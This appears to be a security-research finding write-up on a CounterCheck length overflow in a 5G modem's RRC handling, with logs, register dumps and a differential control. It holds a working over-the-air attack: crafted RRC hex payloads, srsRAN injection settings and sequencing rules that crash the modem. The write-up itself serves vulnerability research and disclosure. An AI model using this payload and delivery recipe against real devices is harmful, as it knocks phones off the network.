# 09 - CounterCheck length overflow (`nrrc_send_counter_check_response`)

**Class:** attacker-chosen length reaching the message-buffer allocator
**Key required:** AS security context **Payload:** 32 B + 202 B, two messages
**Vector:** `dcch-ccresp-abort` (`kind=rrc-seq`) **Reproduced OTA:** yes - fault address
captured, plus a differential control.

## What it is

A CounterCheck whose per-bearer count list overflows the stack slot holding the transmit
length. The corrupted length is then used as the size argument to the message-buffer
allocator:

```
ABORT-PC = 0x8ffc27ea, inside get_mem_for_msg (0x8ffc27ba)   dfar=0x00000000 dfsr=0x080d
```

One defect, two sinks - which one an input gets depends on where the corrupted length
lands, not on anything the attacker controls:

| sink | vector | site | OTA |
|---|---|---|---|
| 1 | `dcch-ccresp-ovf` | `osa_threadx_buff_mgr.c:1035` - the firmware's OWN buffer-overflow detector | **confirmed** |
| 2 | `dcch-ccresp-abort` | `get_mem_for_msg` - the allocator faults instead of tripping the guard | **confirmed** |

> **`osa_threadx_buff_mgr.c:1035` IS NOT A FINGERPRINT FOR THIS DEFECT.** It is the
> allocator's *generic* adjacent-write detector - "Writing in buffer memory beyond the
> allocated size" - and **any** heap overflow reaching a subsequent allocation or free
> trips it. Reaching that site therefore does NOT imply the CounterCheck overflow.
>
> Two independent confirmations of that within this campaign:
> * craft.py's own note on `nasprot-odac-2` says the ODAC overflow ([finding 10](10_odac_heap_overflow.md))
>   is caught by "the same assert the CounterCheck overflow trips" - a completely
>   unrelated defect, same detector.
> * A separate rehost bughunt reaches `1035` deterministically (4/4) via
>   `AuthReq0 -> SMC3 -> RegAccept2 -> AuthReq2`, a sequence containing **no CounterCheck
>   at all**. That is a different, still-unidentified defect; it is NOT covered by this
>   finding and has NOT been reproduced over the air.
>
> Grouping by assert site is the same error as grouping crashes by `dfar`: it merges
> distinct defects that happen to converge on one detector. What ties sinks 1 and 2 here
> is not the site but the *payload* - see the three-byte diff below.

### Both sinks confirmed over the air

`dcch-ccresp-ovf` was reproduced separately, reaching the firmware's own overflow detector:

```
*** DL-DCCH INJECTION FIRED *** replaced 54 bytes with 32 crafted
*** DL-DCCH INJECTION SEQ#1 *** sent 202 crafted bytes on the next SN
[ASSERT] TXAS_SystemAssert Modem Assert: NRRC Task  PS CP assert in file
         PS/sdi/osa/threadx/src/osa_threadx_buff_mgr.c line 1035
         exp=Writing in buffer memory  beyond the allocated size
```

2 of 2 runs killed the CP (slog truncated at 42.8k / 30.7k lines against ~625k for a clean
attach); the assert flushed on the second, the same intermittent-flush behaviour noted below.
Evidence: `evidence/dcch-ccresp-ovf_osa_threadx_buff_mgr_1035.txt`.

**The two payloads differ by three bytes.** `ovf` and `abort` share msg0 byte-for-byte and
differ only at offsets 196-198 of msg1 - direct empirical support for "which sink an input
gets depends on where the corrupted length lands, not on anything else it controls". It is
ONE defect with two sinks, and the count stays at one vulnerability.

Same shape as `bcch-badfree` / `bcch-badfree-fatal`.

## It is a SEQUENCE, and that matters

`kind=rrc-seq`, `point=srb1:DL-DCCH RRC x2`. The craft.py blob is
`[n][id][len][payload]...` **stage framing, not an RRC PDU** - inject it raw and the frame
header goes on the air as protocol (the `dcch-srb3` trap in a new costume). Split it:

```
msg0  32 B   0288a04d00f0010271e0680200395002c700c821b750482c0320000000000000
             RRCReconfiguration -- ADDS THE DRB
msg1 202 B   3a3810fffff87ffffc41fffff0fffff8c3ffffe1fffff207ffffc3ffffe5...
             CounterCheck -- COUNTS IT
```

The two must land on **CONSECUTIVE SNs**: a spent SN is dropped by RLC-AM before any
decoder runs. `SRSRAN_DCCH_INJECT_HEX2` sends msg1 on the next SN immediately after msg0,
through the same `pack_rrc_pdu` path so PDCP assigns consecutive COUNTs and applies real
integrity/ciphering.

## Observed over the air

```
*** DL-DCCH #4 *** srb=1 len=54 head=28866fc054a72b57
*** DL-DCCH INJECTION FIRED *** PDU #4: replaced 54 bytes with 32 crafted
*** DL-DCCH INJECTION SEQ#1 *** sent 202 crafted bytes on the next SN
```

AT silent within 15 s; slog truncates at ~26k lines against ~625k for a clean attach;
`AT+CPIN?` and `AT+C5GREG?` stop answering. Evidence:
`evidence/dcch-ccresp-abort_delivery_and_death.txt`.

## The control - this is what makes it attributable

| run | injected | modem |
|---|---|---|
| vector | msg0 **+ msg1** | **CP dead** at t=15 s, slog truncated at 26k |
| control | msg0 only | **alive**: AT READY for the full 135 s, `C5GREG: 0,8`, 140k slog lines |

Identical payload, slot and delivery - the only difference is the CounterCheck, and only
the run carrying it kills the modem. So the 32-byte RRCReconfiguration is not what breaks
the UE; the CounterCheck is. Evidence:
`evidence/dcch-ccresp-abort_msg0_only_control.txt`.

## The fault, captured

```
[ASSERT] TXAS_SystemAssert Modem Assert: NRRC Task  PS CP assert in file
         chip_drv/chip_module/misc/cp/threadx_assert.c line 7365 exp=Abort exception handler !
[ASSERT] Data Abort Exception on core: 0
[ASSERT] r0 = 0x00000001 r1 = 0x00000000 r2 = 0x0000fffc r3 = 0x0000095b
[ASSERT] r4 = 0x00000000 r5 = 0x0000fffd r6 = 0x0000095b r7 = 0x00000007
[ASSERT] r12 = 0x00000000 sp = 0x911b6030 lr = 0x8ffc27e3  pc = 0x8ffc27f2
```

| | documented | observed |
|---|---|---|
| abort PC | `0x8ffc27ea` | **`0x8ffc27f2`** - +8 bytes, same routine |
| enclosing function | `get_mem_for_msg` @ `0x8ffc27ba` | `pc` is `0x38` into it |
| `dfar` | `0x00000000` | **`r4 = 0x00000000`**, the NULL pointer dereferenced |

Both `pc` and `lr` are inside `get_mem_for_msg` - the message-buffer allocator whose FIRST
ARGUMENT is the size. The register file also shows the corrupted length arriving:
`r2=0x0000fffc`, `r5=0x0000fffd`, `r9=0x0000fff5`, i.e. near-`0xffff` values straight out of
the CounterCheck's `fffff...` pattern, used as a size. Evidence:
`evidence/dcch-ccresp-abort_data_abort_get_mem_for_msg.txt`.

### The assert is INTERMITTENTLY FLUSHED - do not read one clean slog as a negative

The FIRST run of this vector killed the CP identically but wrote **no assert at all**: the
slog ended mid-write at `D*D*`, on the DEVICE'S OWN FILE as well as through the capture
pipe. That is exactly what this fault would be expected to do - a data abort inside the
message-buffer allocator takes out the path the logger itself needs. The second run, same
command, flushed the full register dump.

So for this vector (and plausibly any allocator-corrupting one): **AT going silent with a
truncated slog is a positive, not an inconclusive**, and it is worth simply re-running to
capture the registers. If a re-run will not flush, recover the state out-of-band instead -
the scratch-write → assert-dump path, or `/proc/cptl/modem` read host-side (both
printk-free and OTA-safe), or a probe at `0x8ffc27ea`.

## Delivery

```
SRSRAN_DCCH_INJECT=1
SRSRAN_DCCH_INJECT_MATCH=28866fc0     # Registration Accept slot, BY CONTENT
SRSRAN_DCCH_INJECT_HEX=<msg0>
SRSRAN_DCCH_INJECT_HEX2=<msg1>
SRSRAN_DCCH_INJECT_COUNT=1
```

Content matching is required, not a convenience: the Registration Accept was PDU **#4** in
the crash run and **#5** in the control (an extra Auth Request retransmission shifted it).
A fixed `_SKIP` would have hit a different message in one of the two runs.
